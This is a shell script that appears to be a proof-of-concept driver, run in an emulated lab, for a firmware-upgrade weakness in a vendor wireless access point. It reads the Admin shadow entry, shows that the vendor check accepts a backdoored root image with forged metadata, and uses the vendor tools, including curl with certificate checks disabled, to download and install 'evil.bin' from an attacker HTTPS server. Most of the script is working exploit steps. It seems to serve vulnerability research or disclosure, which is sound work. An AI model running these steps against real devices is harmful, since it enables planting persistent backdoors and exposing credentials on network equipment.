#!/bin/ash
# Guest-side PoC driver (runs as "ash" so that sysupgrade's kill_remaining skips it).
# All tools invoked below (sysupgrade, fwtool, curl, wlc_upgrade, dropbear) are the unmodified
# vendor binaries/scripts from the firmware image.
export PATH=/usr/sbin:/usr/bin:/sbin:/bin
lab() { echo "[lab] $*"; }
lab "observer started: $(cat /tmp/sysinfo/board_name 2>/dev/null) / $(uname -r)"
# Wait for the vendor init (procd) to finish and dropbear to listen.
n=0
while [ $n -lt 60 ]; do
    netstat -lnt 2>/dev/null | grep -q ':22 ' && break
    sleep 2
    n=$((n+1))
done
logread > /lab/bootlog 2>/dev/null
grep -q 'procd: - init complete -' /lab/bootlog && lab "procd: - init complete -"
sleep 3
ifconfig eth0 10.0.2.15 netmask 255.255.255.0 up
ifconfig eth0 | grep -E 'inet addr|HWaddr'
ifconfig lo 127.0.0.1 up 2>/dev/null
# Emulation aid only (not part of the PoC): the device keeps its firmware bank on a UBI/ext4 "data"
# partition that QEMU virt does not have (ramfs reports 0 free blocks -> vendor store() would bail out).
mkdir -p /data; mount -t tmpfs tmpfs /data 2>/dev/null; mkdir -p /data/firmwares
df /data | tail -1

echo "### A. factory-default account state in the running system"
echo "$ cat /etc/passwd | grep '^Admin'"; grep '^Admin' /etc/passwd
echo "$ cat /etc/shadow | grep '^Admin'"; grep '^Admin' /etc/shadow
echo "$ grep -E 'PasswordAuth' /etc/config/dropbear"; grep -E 'PasswordAuth' /etc/config/dropbear
echo "$ ls -l /etc/rc.d/ | grep dropbear"; ls -l /etc/rc.d/ | grep dropbear
echo "$ ps w | grep -E 'dropbear|nginx|uwsgi' | grep -v grep"; ps w | grep -E 'dropbear|nginx|uwsgi' | grep -v grep
echo "$ netstat -lnt | grep -E ':(22|80|443) '"; netstat -lnt | grep -E ':(22|80|443) '

echo "### B. vendor image check (sbin/sysupgrade -> platform_check_image + fwtool_check_image)"
for f in orig evil ctrl_otherboard; do
    echo "$ md5sum /lab/$f.bin"; md5sum /lab/$f.bin
done
echo "$ tar xf /lab/orig.bin -O sysupgrade-snr-ap622-i/root | md5sum"
tar xf /lab/orig.bin -O sysupgrade-snr-ap622-i/root | md5sum
echo "$ tar xf /lab/evil.bin -O sysupgrade-snr-ap622-i/root | md5sum   # root member replaced (backdoored SquashFS)"
tar xf /lab/evil.bin -O sysupgrade-snr-ap622-i/root | md5sum
echo "$ fwtool -q -i /tmp/meta.json /lab/evil.bin; cat /tmp/meta.json   # metadata forged by the attacker"
fwtool -q -i /tmp/meta.json /lab/evil.bin; cat /tmp/meta.json; echo
echo "$ sysupgrade -T /lab/orig.bin"; sysupgrade -T /lab/orig.bin; echo "rc=$?"
echo "$ sysupgrade -T /lab/evil.bin"; sysupgrade -T /lab/evil.bin; echo "rc=$?"
echo "$ sysupgrade -T /lab/ctrl_otherboard.bin"; sysupgrade -T /lab/ctrl_otherboard.bin; echo "rc=$?"
echo "$ sysupgrade -F -T /lab/ctrl_otherboard.bin"; sysupgrade -F -T /lab/ctrl_otherboard.bin; echo "rc=$?"

lab "ssh window open"
sleep 45
lab "ssh window closed"

echo "### C. download channel: attacker HTTPS server with an untrusted (self-signed) certificate"
echo "$ curl --connect-timeout 4 -o /dev/null https://10.0.2.2:8443/evil.bin   # certificate verification ON"
curl -q -sS --connect-timeout 6 --max-time 60 -o /dev/null https://10.0.2.2:8443/evil.bin; echo "rc=$?"
echo "$ curl -k --connect-timeout 4 -o /dev/null https://10.0.2.2:8443/evil.bin   # vendor flag (-k, firmware.lua:22)"
curl -kq -sS --connect-timeout 6 --max-time 60 -o /dev/null https://10.0.2.2:8443/evil.bin; echo "rc=$?"

echo "### D. vendor CLI upgrade against the attacker URL: wlc_upgrade https://10.0.2.2:8443/evil.bin"
lab "invoking vendor wlc_upgrade (unmodified): download -> check -> store -> install"
wlc_upgrade https://10.0.2.2:8443/evil.bin
echo "wlc_upgrade rc=$?"
ls -l /tmp/fw_*.bin 2>/dev/null
md5sum /tmp/fw_*.bin 2>/dev/null
ls -l /data/firmwares 2>/dev/null
echo "$ cat /proc/mtd"; cat /proc/mtd
sleep 20
echo "### E. fallback if the CLI tool stopped before installing: vendor firmware.download() + sysupgrade"
if ! [ -f /tmp/fw_*.bin ]; then
    echo "$ lua -e \"print(require('nws.wlc.firmware').download('https://10.0.2.2:8443/evil.bin'))\""
    p="$(lua -e "print(require('nws.wlc.firmware').download('https://10.0.2.2:8443/evil.bin'))")"
    echo "downloaded: $p"
fi
for f in /tmp/fw_*.bin; do
    [ -f "$f" ] || continue
    echo "$ md5sum $f"; md5sum "$f"
    echo "$ sysupgrade $f"; sysupgrade "$f"; echo "sysupgrade rc=$?"
done
lab "done"
sleep 600
